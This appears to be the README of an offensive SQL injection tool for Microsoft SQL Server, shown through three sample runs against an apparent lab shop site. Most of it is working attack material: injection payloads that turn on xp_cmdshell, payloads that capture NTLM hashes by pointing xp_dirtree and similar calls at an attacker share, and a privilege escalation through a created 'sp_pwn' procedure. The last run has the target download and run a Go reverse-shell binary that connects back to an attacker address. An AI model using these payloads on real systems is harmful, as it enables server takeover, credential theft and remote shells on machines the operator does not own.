# mssql_priv_audit

```
python3 mssql_priv_audit.py --url http://shop.gearvault.local/Default.aspx?search=search=a -p "search"

==============================================================
  MSSQL Injection Privilege Auditor
  Automated privilege enumeration through SQLi
==============================================================
[!] Authorized security testing only.  You are solely responsible
[!] for any legal consequences of misuse.

[*] Target:    http://shop.gearvault.local/Default.aspx?search=search=a
[*] Parameter: search
[*] Close:     "'"
[*] Comment:   '-- -'
[*] Method:    GET


━━━ Technique Detection ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Testing boolean-based blind…
[*]   True  → status 200, ~3760 chars
[*]   False → status 200, ~3760 chars
[+] Boolean blind confirmed (keyword diff)
[*] Testing error-based extraction…
[+] Error-based confirmed (@@SERVERNAME = SHOP-WEB01)
[*] Testing stacked queries (2 s delay)…
[+] Stacked queries confirmed (2.0s)

━━━ Identity ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+] Login: shop_svc
[+] DB User: dbo
[+] Database: GearVaultShop
[+] Server: SHOP-WEB01
[+] Version: Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64) <br>	Oct &nbsp;8 2022 05:58:25 <br>	Copyright (C)

━━━ Server & Database Roles ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+]   sysadmin             → YES
[+]   securityadmin        → YES
[+]   serveradmin          → YES
[+]   setupadmin           → YES
[+]   db_owner             → YES

━━━ db_owner Escalation Check ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+] Database GearVaultShop is TRUSTWORTHY
[+] DB owner: sa
[+]   Owner sa is sysadmin
[+] ★ db_owner escalation to sysadmin is VIABLE

━━━ Impersonation Rights ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Checking EXECUTE AS LOGIN…
[-] No server-level impersonation rights
[*] Checking EXECUTE AS USER…
[-] No database-level impersonation rights

━━━ Linked Servers ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[-] No remote linked servers found

━━━ xp_cmdshell Status ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[!] xp_cmdshell is DISABLED
[*]   show advanced options: OFF

━━━ Exploitation Paths ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+] DIRECT SYSADMIN ACCESS
    ┌─ Enable xp_cmdshell + execute ──────────────────────────
    │ SQL:
    │ EXEC sp_configure 'show advanced options', 1
    │ RECONFIGURE
    │ EXEC sp_configure 'xp_cmdshell', 1
    │ RECONFIGURE
    │ EXEC xp_cmdshell 'whoami'
    │
    │ Single injection payload:
    │ search=a'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami' -- -
    └─────────────────────────────────────────────────────────

[+] NTLM HASH CAPTURE
[*] Start your listener first:
[*]   sudo responder -I <iface>
[*]   impacket-smbserver share . -smb2support
    ┌─ Capture hash via xp_dirtree ───────────────────────────
    │ SQL:
    │ EXEC master..xp_dirtree '\\<YOUR_IP>\share'
    │
    │ Injection payload:
    │ search=a'; EXEC master..xp_dirtree '\\<YOUR_IP>\share' -- -
    └─────────────────────────────────────────────────────────
    ┌─ Capture hash via xp_fileexist ─────────────────────────
    │ SQL:
    │ EXEC master..xp_fileexist '\\<YOUR_IP>\share\file'
    │
    │ Injection payload:
    │ search=a'; EXEC master..xp_fileexist '\\<YOUR_IP>\share\file' -- -
    └─────────────────────────────────────────────────────────
    ┌─ Capture hash via xp_subdirs ───────────────────────────
    │ SQL:
    │ EXEC master..xp_subdirs '\\<YOUR_IP>\share'
    │
    │ Injection payload:
    │ search=a'; EXEC master..xp_subdirs '\\<YOUR_IP>\share' -- -
    └─────────────────────────────────────────────────────────

━━━ Summary ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Login:     shop_svc
[*] DB User:   dbo
[*] Database:  GearVaultShop
[*] Server:    SHOP-WEB01
[+] ★ SYSADMIN — full server control
[+] Stacked queries: YES (command execution possible)
[*] xp_cmdshell: disabled (enable with sysadmin)

[*] Total requests: 26
```

Stacked Queries

```
python3 mssql_priv_audit.py --url "http://shop.gearvault.local/Default.aspx?search=a" -p "search" --exec-url "http://shop.gearvault.local/Product.aspx?id=1" --exec-param id

==============================================================
  MSSQL Injection Privilege Auditor
  Automated privilege enumeration through SQLi
==============================================================
[!] Authorized security testing only.  You are solely responsible
[!] for any legal consequences of misuse.

[*] Target:    http://shop.gearvault.local/Default.aspx?search=a
[*] Parameter: search
[*] Close:     "'"
[*] Comment:   '-- -'
[*] Method:    GET


━━━ Technique Detection ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Testing boolean-based blind…
[*]   True  → status 200, ~3746 chars
[*]   False → status 200, ~3746 chars
[+] Boolean blind confirmed (keyword diff)
[*] Testing error-based extraction…
[+] Error-based confirmed (@@SERVERNAME = SHOP-WEB01)
[*] Testing stacked queries (2 s delay)…
[+] Stacked queries confirmed (2.0s)
[*] Exec URL:  http://shop.gearvault.local/Product.aspx?id=1
[*] Exec Param:id

━━━ Exec Endpoint — Stacked Query Test ━━━━━━━━━━━━━━━━━━━━━
[*] Testing stacked queries (2 s delay)…
[!] Stacked queries not confirmed (0.0s)
[!] Stacked queries not confirmed on exec endpoint
[*] Main endpoint has stacked queries — using it instead

━━━ Identity ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+] Login: shop_svc
[+] DB User: dbo
[+] Database: GearVaultShop
[+] Server: SHOP-WEB01
[+] Version: Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64) <br>	Oct &nbsp;8 2022 05:58:25 <br>	Copyright (C)

━━━ Server & Database Roles ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+]   sysadmin             → YES
[+]   securityadmin        → YES
[+]   serveradmin          → YES
[+]   setupadmin           → YES
[+]   db_owner             → YES

━━━ db_owner Escalation Check ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+] Database GearVaultShop is TRUSTWORTHY
[+] DB owner: sa
[+]   Owner sa is sysadmin
[+] ★ db_owner escalation to sysadmin is VIABLE

━━━ Impersonation Rights ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Checking EXECUTE AS LOGIN…
[-] No server-level impersonation rights
[*] Checking EXECUTE AS USER…
[-] No database-level impersonation rights

━━━ Linked Servers ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[-] No remote linked servers found

━━━ xp_cmdshell Status ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[!] xp_cmdshell is DISABLED
[*]   show advanced options: OFF

━━━ Exploitation Paths ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+] DIRECT SYSADMIN ACCESS
    ┌─ Enable xp_cmdshell + execute ──────────────────────────
    │ SQL:
    │ EXEC sp_configure 'show advanced options', 1
    │ RECONFIGURE
    │ EXEC sp_configure 'xp_cmdshell', 1
    │ RECONFIGURE
    │ EXEC xp_cmdshell 'whoami'
    │
    │ Single injection payload:
    │ a'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami' -- -
    └─────────────────────────────────────────────────────────

[+] NTLM HASH CAPTURE
[*] Start your listener first:
[*]   sudo responder -I <iface>
[*]   impacket-smbserver share . -smb2support
    ┌─ Capture hash via xp_dirtree ───────────────────────────
    │ SQL:
    │ EXEC master..xp_dirtree '\\<YOUR_IP>\share'
    │
    │ Injection payload:
    │ a'; EXEC master..xp_dirtree '\\<YOUR_IP>\share' -- -
    └─────────────────────────────────────────────────────────
    ┌─ Capture hash via xp_fileexist ─────────────────────────
    │ SQL:
    │ EXEC master..xp_fileexist '\\<YOUR_IP>\share\file'
    │
    │ Injection payload:
    │ a'; EXEC master..xp_fileexist '\\<YOUR_IP>\share\file' -- -
    └─────────────────────────────────────────────────────────
    ┌─ Capture hash via xp_subdirs ───────────────────────────
    │ SQL:
    │ EXEC master..xp_subdirs '\\<YOUR_IP>\share'
    │
    │ Injection payload:
    │ a'; EXEC master..xp_subdirs '\\<YOUR_IP>\share' -- -
    └─────────────────────────────────────────────────────────

━━━ Summary ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Login:     shop_svc
[*] DB User:   dbo
[*] Database:  GearVaultShop
[*] Server:    SHOP-WEB01
[+] ★ SYSADMIN — full server control
[+] Stacked queries: YES (command execution possible)
[*] xp_cmdshell: disabled (enable with sysadmin)

[*] Total requests: 26
```

Reverse Shell

```
python3 mssql_priv_audit.py \
  --url 'http://shop.gearvault.local/Default.aspx?search=a' \
  -p search --escalate --rev \ 
  --shell-type go --attacker-ip 192.168.211.2 \
  --port 4444 --http-port 80

==============================================================
  MSSQL Injection Privilege Auditor
  Automated privilege enumeration through SQLi
==============================================================
[!] Authorized security testing only.  You are solely responsible
[!] for any legal consequences of misuse.

[*] Target:    http://shop.gearvault.local/Default.aspx?search=a
[*] Parameter: search
[*] Close:     "'"
[*] Comment:   '-- -'
[*] Method:    GET

[+] Go found: go version go1.27.5 linux/amd64

━━━ Technique Detection ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Testing boolean-based blind…
[*]   True  → status 200, ~3746 chars
[*]   False → status 200, ~3746 chars
[+] Boolean blind confirmed (keyword diff)
[*] Testing error-based extraction…
[+] Error-based confirmed (@@SERVERNAME = SHOP-WEB01)
[*] Testing stacked queries (2 s delay)…
[+] Stacked queries confirmed (2.0s)

━━━ Identity ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+] Login: shop_svc
[+] DB User: dbo
[+] Database: GearVaultShop
[+] Server: SHOP-WEB01
[+] Version: Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64) <br>	Oct &nbsp;8 2022 05:58:25 <br>	Copyright (C)

━━━ Server & Database Roles ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+]   sysadmin             → YES
[+]   securityadmin        → YES
[+]   serveradmin          → YES
[+]   setupadmin           → YES
[+]   db_owner             → YES

━━━ db_owner Escalation Check ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[+] Database GearVaultShop is TRUSTWORTHY
[+] DB owner: sa
[+]   Owner sa is sysadmin
[+] ★ db_owner escalation to sysadmin is VIABLE

━━━ Impersonation Rights ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Checking EXECUTE AS LOGIN…
[-] No server-level impersonation rights
[*] Checking EXECUTE AS USER…
[-] No database-level impersonation rights

━━━ Linked Servers ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[-] No remote linked servers found

━━━ xp_cmdshell Status ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[!] xp_cmdshell is DISABLED
[*]   show advanced options: OFF

━━━ Active Escalation ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[*] Already sysadmin — enabling xp_cmdshell…
[-]   Could not enable xp_cmdshell
[!] Direct sp_configure failed (stale connection token)
[!] Falling back to EXECUTE AS OWNER procedure…
[+] Step 1: TRUSTWORTHY already ON
[*] Step 2: Creating escalation procedure (sp_pwn)…
[+]   sp_pwn created
[*] Step 3: Executing sp_pwn…
[+]   shop_svc → SYSADMIN
[!]   xp_cmdshell not verified

━━━ Reverse Shell (Go binary) → 192.168.211.2:4444 ━━━━━━━━━
[*] Cross-compiling for Windows (amd64)…
[+] Compiled zvqiogsd.exe (2290 KB)
[*] Starting HTTP server on :80 to host zvqiogsd.exe…
[+] Serving at http://192.168.211.2:80/zvqiogsd.exe
[*]   Catch the shell:  nc -lvnp 4444

[*] Sending download + execute via xp_cmdshell…
[*]   HTTP ← 10.0.0.5  GET /zvqiogsd.exe HTTP/1.1
[*]   HTTP ← 10.0.0.5  GET /zvqiogsd.exe HTTP/1.1
[*]   Request timed out (command likely still executing)
[+] Payload sent — check your listener
[*]   HTTP server staying alive for 30 s (Ctrl-C to stop early)
```

Make sure you have a listener running 





                                           
